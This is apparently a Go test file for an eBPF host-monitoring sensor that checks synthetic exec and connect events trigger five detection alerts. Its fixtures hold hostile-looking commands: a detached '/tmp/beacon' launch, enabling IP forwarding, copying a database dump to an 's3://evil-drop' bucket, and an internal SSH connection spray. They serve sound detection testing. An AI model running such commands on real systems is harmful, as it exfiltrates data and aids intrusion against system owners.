package ebpfmon

import (
	"encoding/binary"
	"net"
	"testing"
	"time"

	"github.com/atrium-solutions/watchd/internal/alert"
	"github.com/atrium-solutions/watchd/internal/config"
	"github.com/atrium-solutions/watchd/internal/hostmon"
)

func TestEmbeddedBPFSpecValid(t *testing.T) {
	spec, err := LoadSpec()
	if err != nil {
		t.Fatalf("LoadSpec failed on embedded watchd_sensors_bpfel.o: %v", err)
	}
	for _, prog := range []string{"handle_execve", "handle_connect"} {
		if _, ok := spec.Programs[prog]; !ok {
			t.Fatalf("missing expected BPF program %q in embedded ELF", prog)
		}
	}
	if _, ok := spec.Maps["events"]; !ok {
		t.Fatalf("missing expected ringbuf map 'events' in embedded ELF")
	}
}

func encodeExecRecord(pid, uid uint32, comm, filename string, argv []string) []byte {
	buf := make([]byte, execEventSize)
	binary.LittleEndian.PutUint32(buf[0:4], EventKindExec)
	binary.LittleEndian.PutUint32(buf[4:8], pid)
	binary.LittleEndian.PutUint32(buf[8:12], uid)
	binary.LittleEndian.PutUint32(buf[12:16], uint32(len(argv)))
	copy(buf[16:16+commLen], comm)
	copy(buf[16+commLen:16+commLen+pathLen], filename)
	off := 16 + commLen + pathLen
	for i := 0; i < len(argv) && i < argvMaxSlots; i++ {
		copy(buf[off:off+argvSlotLen], argv[i])
		off += argvSlotLen
	}
	return buf
}

func encodeConnectRecord(pid, uid uint32, comm, ipStr string, port uint16) []byte {
	buf := make([]byte, connectEventSize)
	binary.LittleEndian.PutUint32(buf[0:4], EventKindConnect)
	binary.LittleEndian.PutUint32(buf[4:8], pid)
	binary.LittleEndian.PutUint32(buf[8:12], uid)
	copy(buf[12:16], net.ParseIP(ipStr).To4())
	binary.LittleEndian.PutUint16(buf[16:18], port)
	binary.LittleEndian.PutUint16(buf[18:20], 2) // AF_INET
	copy(buf[20:20+commLen], comm)
	return buf
}

func TestDispatchExecAndConnectEvents(t *testing.T) {
	cfg := config.Default()
	cfg.Alert.CooldownSeconds = 0
	cfg.Alert.MinSeverity = "P2"
	cfg.Alert.Silent = true
	cfg.HostMonitor.InternalSprayThreshold = 3

	disp, err := alert.NewDispatcher(cfg.Alert, "ebpf-test")
	if err != nil {
		t.Fatal(err)
	}
	defer disp.Close()

	hm := hostmon.New(cfg.HostMonitor, nil, disp)
	now := time.Now()

	// 1. Millisecond-lived setsid nohup from /tmp (HOST-12)
	if err := DispatchRecord(hm, encodeExecRecord(901, 0, "sh", "/usr/bin/setsid", []string{"setsid", "nohup", "/tmp/beacon"}), now); err != nil {
		t.Fatal(err)
	}
	// 2. Millisecond-lived sysctl ip_forward=1 (HOST-22)
	if err := DispatchRecord(hm, encodeExecRecord(902, 0, "sysctl", "/sbin/sysctl", []string{"sysctl", "-w", "net.ipv4.ip_forward=1"}), now); err != nil {
		t.Fatal(err)
	}
	// 3. Millisecond-lived aws s3 cp to external bucket (HOST-19)
	if err := DispatchRecord(hm, encodeExecRecord(903, 0, "aws", "/usr/bin/aws", []string{"aws", "s3", "cp", "/tmp/db.sql", "s3://evil-drop/db.sql"}), now); err != nil {
		t.Fatal(err)
	}
	// 4. Outbound sshd connect to public IP (HOST-16)
	if err := DispatchRecord(hm, encodeConnectRecord(904, 0, "sshd-session", "198.51.100.44", 443), now); err != nil {
		t.Fatal(err)
	}
	// 5. Three outbound ssh SYN connects to internal hosts on port 22 (HOST-17)
	for i, ip := range []string{"10.0.1.10", "10.0.1.11", "10.0.1.12"} {
		if err := DispatchRecord(hm, encodeConnectRecord(uint32(910+i), 0, "ssh", ip, 22), now); err != nil {
			t.Fatal(err)
		}
	}

	// Expect 5 alerts: HOST-12, HOST-22, HOST-19, HOST-16, HOST-17
	if got := disp.TotalCount(); got != 5 {
		t.Fatalf("expected 5 real-time eBPF alerts, got %d", got)
	}
}
